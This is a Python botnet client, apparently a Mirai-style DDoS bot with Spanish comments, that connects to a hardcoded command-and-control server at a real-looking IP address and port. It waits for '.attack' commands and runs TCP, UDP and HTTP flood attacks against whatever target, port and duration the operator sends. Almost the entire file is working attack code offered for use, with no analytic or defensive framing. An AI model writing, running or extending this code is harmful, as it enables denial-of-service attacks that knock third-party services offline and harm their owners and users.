#!/usr/bin/env python3
import socket
import threading
import time
import random
import sys
import os

print("""
\x1b[94m  ____  _                 _   ___       _   
 |  _ \(_)___ _ __   __ _| | |_ _|_ __ | |_ 
 | | | | / __| '_ \ / _` | |  | || '_ \| __|
 | |_| | \__ \ |_) | (_| | |  | || | | | |_ 
 |____/|_|___/ .__/ \__,_|_| |___|_| |_|\__|
             |_|  Bot v1.0
\x1b[0m
""")

class MiraiBot:
    def __init__(self, cnc_host='172.96.140.62', cnc_port=14037):
        self.cnc_host = cnc_host
        self.cnc_port = cnc_port
        self.bot_id = None
        self.running = True
        self.attacking = False
        self.attack_threads = []
        self.sock = None
        self.last_heartbeat = time.time()
        
        # User agents para HTTP
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
            'curl/7.68.0',
        ]
        
    def connect_to_cnc(self):
        """Conecta al servidor CNC"""
        try:
            self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.sock.settimeout(30)
            print(f"\x1b[92m[+] Conectando a {self.cnc_host}:{self.cnc_port}...\x1b[0m")
            self.sock.connect((self.cnc_host, self.cnc_port))
            
            # Enviar identificación
            heartbeat_msg = f"HEARTBEAT:x86_64\n"
            self.sock.send(heartbeat_msg.encode())
            
            # Recibir ID del bot
            response = self.sock.recv(1024).decode()
            if response.startswith("BOT_ID"):
                self.bot_id = response.split()[1]
                print(f"\x1b[92m[+] Conectado como Bot ID: {self.bot_id}\x1b[0m")
                print(f"\x1b[94m[+] Esperando comandos...\x1b[0m")
                return True
            
        except Exception as e:
            print(f"\x1b[91m[-] Error conectando: {e}\x1b[0m")
            return False
    
    def tcp_flood(self, target, port, duration):
        """Ataque TCP flood"""
        print(f"\x1b[93m[TCP] Atacando {target}:{port} por {duration}s...\x1b[0m")
        end_time = time.time() + duration
        packets_sent = 0
        
        while time.time() < end_time and self.attacking:
            try:
                # Crear múltiples sockets
                for _ in range(50):
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(1)
                    try:
                        sock.connect((target, port))
                        sock.send(random._urandom(1024))
                        packets_sent += 1
                        sock.close()
                    except:
                        pass
                
                # Pequeña pausa
                time.sleep(0.01)
                
            except:
                pass
        
        print(f"\x1b[92m[TCP] Enviados {packets_sent} paquetes\x1b[0m")
    
    def udp_flood(self, target, port, duration):
        """Ataque UDP flood"""
        print(f"\x1b[93m[UDP] Atacando {target}:{port} por {duration}s...\x1b[0m")
        end_time = time.time() + duration
        packets_sent = 0
        bytes_sent = 0
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            
            while time.time() < end_time and self.attacking:
                # Enviar ráfaga de paquetes
                for _ in range(100):
                    payload = random._urandom(1400)
                    try:
                        sock.sendto(payload, (target, port))
                        packets_sent += 1
                        bytes_sent += len(payload)
                    except:
                        break
                
                time.sleep(0.001)
            
            sock.close()
            
        except Exception as e:
            print(f"\x1b[91m[UDP] Error: {e}\x1b[0m")
        
        mb_sent = bytes_sent / (1024 * 1024)
        print(f"\x1b[92m[UDP] {packets_sent} paquetes, {mb_sent:.2f} MB\x1b[0m")
    
    def http_flood(self, target, port, duration):
        """Ataque HTTP flood"""
        print(f"\x1b[93m[HTTP] Atacando {target}:{port} por {duration}s...\x1b[0m")
        end_time = time.time() + duration
        requests_sent = 0
        
        def make_request():
            nonlocal requests_sent
            import urllib.request
            import urllib.error
            
            while time.time() < end_time and self.attacking:
                try:
                    url = f"http://{target}:{port}/"
                    headers = {'User-Agent': random.choice(self.user_agents)}
                    req = urllib.request.Request(url, headers=headers)
                    
                    try:
                        urllib.request.urlopen(req, timeout=5)
                        requests_sent += 1
                    except:
                        pass
                    
                    time.sleep(0.1)
                    
                except:
                    pass
        
        # Iniciar múltiples threads
        threads = []
        for _ in range(100):
            t = threading.Thread(target=make_request)
            t.daemon = True
            t.start()
            threads.append(t)
        
        # Esperar duración del ataque
        time.sleep(duration)
        
        print(f"\x1b[92m[HTTP] {requests_sent} requests enviadas\x1b[0m")
    
    def handle_attack(self, method, target, port, duration):
        """Manejador de ataques"""
        method = method.upper()
        self.attacking = True
        
        if method == "TCP":
            self.tcp_flood(target, port, duration)
        elif method == "UDP":
            self.udp_flood(target, port, duration)
        elif method == "HTTP":
            self.http_flood(target, port, duration)
        else:
            print(f"\x1b[91m[-] Método desconocido: {method}\x1b[0m")
        
        self.attacking = False
    
    def stop_all_attacks(self):
        """Detener todos los ataques"""
        self.attacking = False
        print("\x1b[93m[+] Deteniendo ataques...\x1b[0m")
    
    def listen_for_commands(self):
        """Escucha comandos del CNC"""
        while self.running:
            try:
                if not self.sock:
                    time.sleep(5)
                    if not self.connect_to_cnc():
                        continue
                
                self.sock.settimeout(5)
                data = self.sock.recv(1024).decode()
                
                if not data:
                    print("\x1b[91m[-] Conexión perdida, reconectando...\x1b[0m")
                    self.sock.close()
                    time.sleep(5)
                    self.connect_to_cnc()
                    continue
                
                # Procesar comandos
                commands = data.strip().split('\n')
                for cmd in commands:
                    cmd = cmd.strip()
                    
                    if cmd == "PING":
                        self.sock.send(b"PONG\n")
                        self.last_heartbeat = time.time()
                    
                    elif cmd.startswith(".attack"):
                        # Formato: .attack TCP 1.1.1.1 80 60
                        parts = cmd.split()
                        if len(parts) == 5:
                            method = parts[1]
                            target = parts[2]
                            port = int(parts[3])
                            duration = int(parts[4])
                            
                            # Iniciar ataque en nuevo thread
                            t = threading.Thread(
                                target=self.handle_attack,
                                args=(method, target, port, duration)
                            )
                            t.daemon = True
                            t.start()
                            self.attack_threads.append(t)
                    
                    elif cmd == ".stop":
                        self.stop_all_attacks()
                    
                    elif cmd:
                        print(f"\x1b[94m[CMD] {cmd}\x1b[0m")
                
            except socket.timeout:
                continue
            except Exception as e:
                print(f"\x1b[91m[-] Error: {e}\x1b[0m")
                time.sleep(5)
    
    def run(self):
        """Ejecutar bot"""
        # Conectar al CNC
        while not self.connect_to_cnc():
            print("\x1b[93m[+] Reintentando en 10s...\x1b[0m")
            time.sleep(10)
        
        # Escuchar comandos
        try:
            self.listen_for_commands()
        except KeyboardInterrupt:
            print("\n\x1b[93m[+] Deteniendo bot...\x1b[0m")
            self.running = False
            self.stop_all_attacks()
            if self.sock:
                self.sock.close()


if __name__ == "__main__":
    bot = MiraiBot('172.96.140.62', 14037)
    bot.run()
